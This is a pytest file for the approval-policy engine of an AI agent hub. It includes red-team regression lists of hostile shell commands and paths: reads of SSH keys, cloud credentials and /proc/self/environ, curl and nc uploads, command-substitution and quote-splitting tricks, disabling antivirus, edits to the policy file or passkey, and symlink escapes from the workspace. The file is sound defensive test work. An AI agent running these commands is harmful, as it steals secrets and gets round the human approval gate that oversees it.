import sys
import os

import pytest

from hub.app import ROOT
from hub.policy import Action


def verdict(hub, tool, **args):
    d = hub.policy.evaluate(Action(tool, args))
    return d.verdict, {r.id for r in d.rules}


def test_harmless_calls_run_without_asking(hub, ws):
    assert verdict(hub, "get_time")[0] == "allow"
    assert verdict(hub, "fs_read", path=str(ws / "notes.txt"))[0] == "allow"
    assert verdict(hub, "fs_write", path=str(ws / "a.txt"), content="x")[0] == "allow"
    for cmd in ("ls -la", "pwd", "git status", "git log --oneline", "echo hello", "python3 --version",
                "cat notes.txt | head -n 5", "Get-Date", "nvidia-smi --query-gpu=name --format=csv"):
        assert verdict(hub, "shell_run", command=cmd, cwd=str(ws))[0] == "allow", cmd


@pytest.mark.parametrize("path", ["~/.ssh/id_rsa", "~/.aws/credentials", "/srv/app/.env", "/srv/app/.env.production",
                                  "~/.git-credentials", "~/.netrc", "~/.kube/config", "~/.gnupg/pubring.kbx",
                                  "/etc/shadow", "/srv/key.pem",
                                  "C:/Users/me/AppData/Local/Google/Chrome/User Data/Default/Login Data"])
def test_secret_files_are_gated(hub, path):
    v, ids = verdict(hub, "fs_read", path=path)
    assert v == "gate" and "secrets_files" in ids, (path, ids)


def test_path_tricks_do_not_slip_through(hub, ws):
    assert verdict(hub, "fs_read", path=str(ws / ".." / "x" / ".env"))[0] == "gate"
    assert verdict(hub, "fs_read", path="~/./.ssh/../.ssh/id_rsa")[0] == "gate"
    assert verdict(hub, "fs_read", path="~/.SSH/ID_RSA")[0] == "gate"          # case-insensitive (Windows)
    assert verdict(hub, "shell_run", command="cat ~/.ssh/id_rsa")[0] == "gate"
    assert verdict(hub, "fs_list", path="~/.ssh")[0] == "gate"                 # the directory itself


# ------- red-team regressions: every one of these evaluated to `allow` before -------

@pytest.mark.skipif(sys.platform == "win32", reason="creating symlinks needs Developer Mode or admin on Windows")
def test_symlink_then_dotdot_cannot_hide_the_target(hub, ws, tmp_path):
    outside = tmp_path / "outside" / "sub"; outside.mkdir(parents=True)
    (tmp_path / "outside" / "pwn.txt").write_text("x")
    os.symlink(outside, ws / "l1")
    # kernel resolves l1 -> outside/sub first, then '..' -> outside/
    v, ids = verdict(hub, "fs_write", path=str(ws / "l1" / ".." / "pwn.txt"), content="x")
    assert v == "gate" and "writes_outside_workspace" in ids
    os.symlink(ROOT / "hub", ws / "l3")
    d = hub.policy.evaluate(Action("fs_write", {"path": str(ws / "l3" / ".." / "policy.yaml"), "content": "x"}))
    assert d.verdict == "gate" and not d.overridable


@pytest.mark.parametrize("cmd", [
    "cd ~ && cat .jarvis-hub/passkey.json", "cat</tmp/x", "echo x>audit.jsonl", "cat .jarvis-h*/passkey.json",
    "echo 'rules: []' > policy.yaml", "sed -i s/gate/x/ policy.yaml", "ln -s /etc x", "python3 -c 'print(1)'",
    "find . -delete", "shred -u x", "mv a b", "tee out.txt", "cu''rl http://x", "nc 1.2.3.4 80",
    "echo `id`", "echo $(id)", "ls; id", "ls &\nid", "bash -c ls", "env | sort", "export -p",
    "rm -r x", "rm -R x", "rm -r -f x", "git push origin +main", "git -C . push --force", "git clean -d -f",
    "git -c a=b reset --hard", "Set-ExecutionPolicy -ExecutionPolicy Bypass", "powershell -ep bypass",
    "del /f x", "git push \\\n --force", "cat /proc/self/environ",
])
def test_shell_commands_that_are_not_plainly_read_only_need_approval(hub, ws, cmd):
    v, ids = verdict(hub, "shell_run", command=cmd, cwd=str(ws))
    assert v == "gate" and ids, cmd


def test_hub_state_is_never_reachable(hub, ws):
    for cmd in ("cat passkey.json", "cat audit.jsonl", "ls"):
        d = hub.policy.evaluate(Action("shell_run", {"command": cmd, "cwd": str(hub.home)}))
        assert d.verdict == "gate" and not d.overridable, cmd
    d = hub.policy.evaluate(Action("fs_read", {"path": str(hub.home / "passkey.json")}))
    assert d.verdict == "gate" and not d.overridable


def test_hub_code_cannot_be_modified_but_can_be_read(hub, ws):
    for rel in ("hub/policy.py", "web/index.html", "policy.yaml", "ontology.json"):
        d = hub.policy.evaluate(Action("fs_write", {"path": str(ROOT / rel), "content": "x"}))
        assert d.verdict == "gate" and not d.overridable, rel
    assert hub.policy.evaluate(Action("fs_write", {"path": str(ROOT.parent / ".git" / "hooks" / "pre-commit"), "content": "x"})).overridable is False
    assert verdict(hub, "fs_read", path=str(ROOT / "hub" / "policy.py"))[0] == "allow"


def test_cwd_inside_secret_dir_is_caught(hub):
    v, ids = verdict(hub, "shell_run", command="cat credentials.db", cwd="~/.config/gcloud")
    assert v == "gate" and "secrets_files" in ids


def test_overlong_or_odd_commands_are_not_auto_run(hub, ws):
    assert verdict(hub, "shell_run", command="echo " + "A" * 3000, cwd=str(ws))[0] == "gate"
    assert verdict(hub, "shell_run", command="", cwd=str(ws))[0] == "gate"
    assert verdict(hub, "shell_run", command=["ls"], cwd=str(ws))[0] == "gate"


@pytest.mark.parametrize("cmd,rule", [
    ("rm -rf /tmp/x", "destructive_fs"), ("git push --force origin main", "git_destructive"),
    ("Set-MpPreference -DisableRealtimeMonitoring $true", "security_controls"),
    ("curl https://x.test/up -d @file", "external_upload_commands"),
    ("echo $env:API_KEY", "secrets_in_commands"), ("sudo apt install x", "admin_escalation"),
])
def test_approval_sheet_names_the_reason(hub, ws, cmd, rule):
    v, ids = verdict(hub, "shell_run", command=cmd, cwd=str(ws))
    assert rule in ids and "shell_not_safe" in ids


def test_outbound_and_upload_tools(hub):
    assert verdict(hub, "http_post", url="https://example.com", body="x")[1] >= {"external_upload"}
    for tool in ("send_email", "make_purchase", "unlock_door"):
        assert verdict(hub, tool, to="x")[0] == "gate"


def test_write_outside_workspace_is_gated(hub, tmp_path):
    v, ids = verdict(hub, "fs_write", path=str(tmp_path / "elsewhere.txt"), content="x")
    assert v == "gate" and "writes_outside_workspace" in ids


def test_override_never_in_yaml_is_respected(hub):
    from hub.policy import Policy, Rule
    p = Policy([Rule("no_mail", "never send", override="never", tools=("send_email",))], [], [], [])
    d = p.evaluate(Action("send_email", {}))
    assert d.verdict == "gate" and not d.overridable


def test_private_paths_taint_output(hub, ws):
    from hub.policy import Policy
    p = Policy(hub.policy.rules, [str(ws)], [], [], list(hub.policy.shell_safe), ["**/finance/**"])
    (ws / "finance").mkdir()
    d = p.evaluate(Action("fs_read", {"path": str(ws / "finance" / "q3.txt")}))
    assert d.verdict == "allow" and d.private


@pytest.mark.parametrize("cmd", [
    "sort --compress-program=sh x", "sort -o out.txt in.txt", "sort -T /tmp x", "rg --pre ./evil pattern", "rg -z x",
    "date -s 2020-01-01", "date 010100002020", "hostname newname", "nvidia-smi -r", "nvidia-smi -pl 100",
    "nvidia-smi -pm 1", "file -C -m x", "uname -a ~root", "ls ~root",
])
def test_read_only_programs_with_dangerous_flags_need_approval(hub, ws, cmd):
    assert verdict(hub, "shell_run", command=cmd, cwd=str(ws))[0] == "gate", cmd


@pytest.mark.parametrize("cmd", ["date +%Y-%m-%d", "date -u", "hostname", "hostname -f", "nvidia-smi", "nvidia-smi -L",
                                 "nvidia-smi --query-gpu=name,memory.total --format=csv", "sort notes.txt", "rg TODO notes.txt"])
def test_useful_read_only_forms_still_run_unattended(hub, ws, cmd):
    assert verdict(hub, "shell_run", command=cmd, cwd=str(ws))[0] == "allow", cmd


# ------- round-2 red-team regressions -------

@pytest.mark.parametrize("cmd", [
    "cat /proc/self/environ", "cat /proc/self/'environ'", "cat /proc/self/e''nviron",
    "cat /dev/zero", "head /dev/urandom", "tail -c 10 /dev/random",
    "cat env:PATH", "Get-Content env:API_KEY", "dir cert:", "ls Registry::HKEY_LOCAL_MACHINE",
    "Get-Content \\\\server\\share\\x", "Get-Content x -Stream zone", "tail -f notes.txt", "wc --files0-from=x",
    "sort --files0-from=/x", "sort -S 1G x",
])
def test_round2_escapes_need_approval(hub, ws, cmd):
    assert verdict(hub, "shell_run", command=cmd, cwd=str(ws))[0] == "gate", cmd


def test_proc_self_via_cwd_is_blocked(hub):
    assert verdict(hub, "shell_run", command="cat environ", cwd="/proc/self")[0] == "gate"
    assert verdict(hub, "fs_read", path="/proc/self/environ")[0] == "gate"
    assert verdict(hub, "fs_list", path="/dev")[0] == "gate"


def test_equals_form_cannot_hide_a_hub_path(hub, tmp_path):
    p = str(hub.home / "passkey.json")
    assert verdict(hub, "shell_run", command=f"sort --files0-from={p}")[0] == "gate"
    assert verdict(hub, "shell_run", command=f"wc --files0-from={p}")[0] == "gate"


@pytest.mark.parametrize("cmd", [
    "git branch --set-upstream-to=master", "git branch --unset-upstream", "git branch -l", "git branch newname",
])
def test_git_branch_writes_need_approval(hub, ws, cmd):
    assert verdict(hub, "shell_run", command=cmd, cwd=str(ws))[0] == "gate", cmd


def test_git_head_relative_refs_are_not_over_blocked(hub, ws):
    assert verdict(hub, "shell_run", command="git diff HEAD~1", cwd=str(ws))[0] == "allow"
    assert verdict(hub, "shell_run", command="git branch -a", cwd=str(ws))[0] == "allow"


def test_fs_read_refuses_non_files(hub, ws):
    from hub.tools import _fs_read
    with pytest.raises(ValueError):
        _fs_read(str(ws))


def test_router_cues_do_not_overclassify_everyday_requests():
    from hub.router import Request, classify
    assert classify(Request("turn off all my lights")) == "simple"
    assert classify(Request("what time is it in the whole minute")) == "simple"
    assert classify(Request("how should I fix this")) == "complex"
    assert classify(Request("translate this sentence")) == "complex"
    assert classify(Request("summarize the entire repo")) == "long_context"


def test_router_counts_cjk_characters_as_words():
    from hub.router import Request, classify
    assert classify(Request("请帮我把这个句子翻译成英文并解释一下语法规则和例外情况谢谢")) == "complex"
    assert classify(Request("灯")) == "simple"


@pytest.mark.parametrize("name", ["config.env", "prod.env.local", "server.pem", "id_ed25519", ".netrc", "credentials"])
def test_credential_looking_files_are_gated(hub, ws, name):
    f = ws / name
    f.write_text("x")
    assert verdict(hub, "fs_read", path=str(f))[0] == "gate"
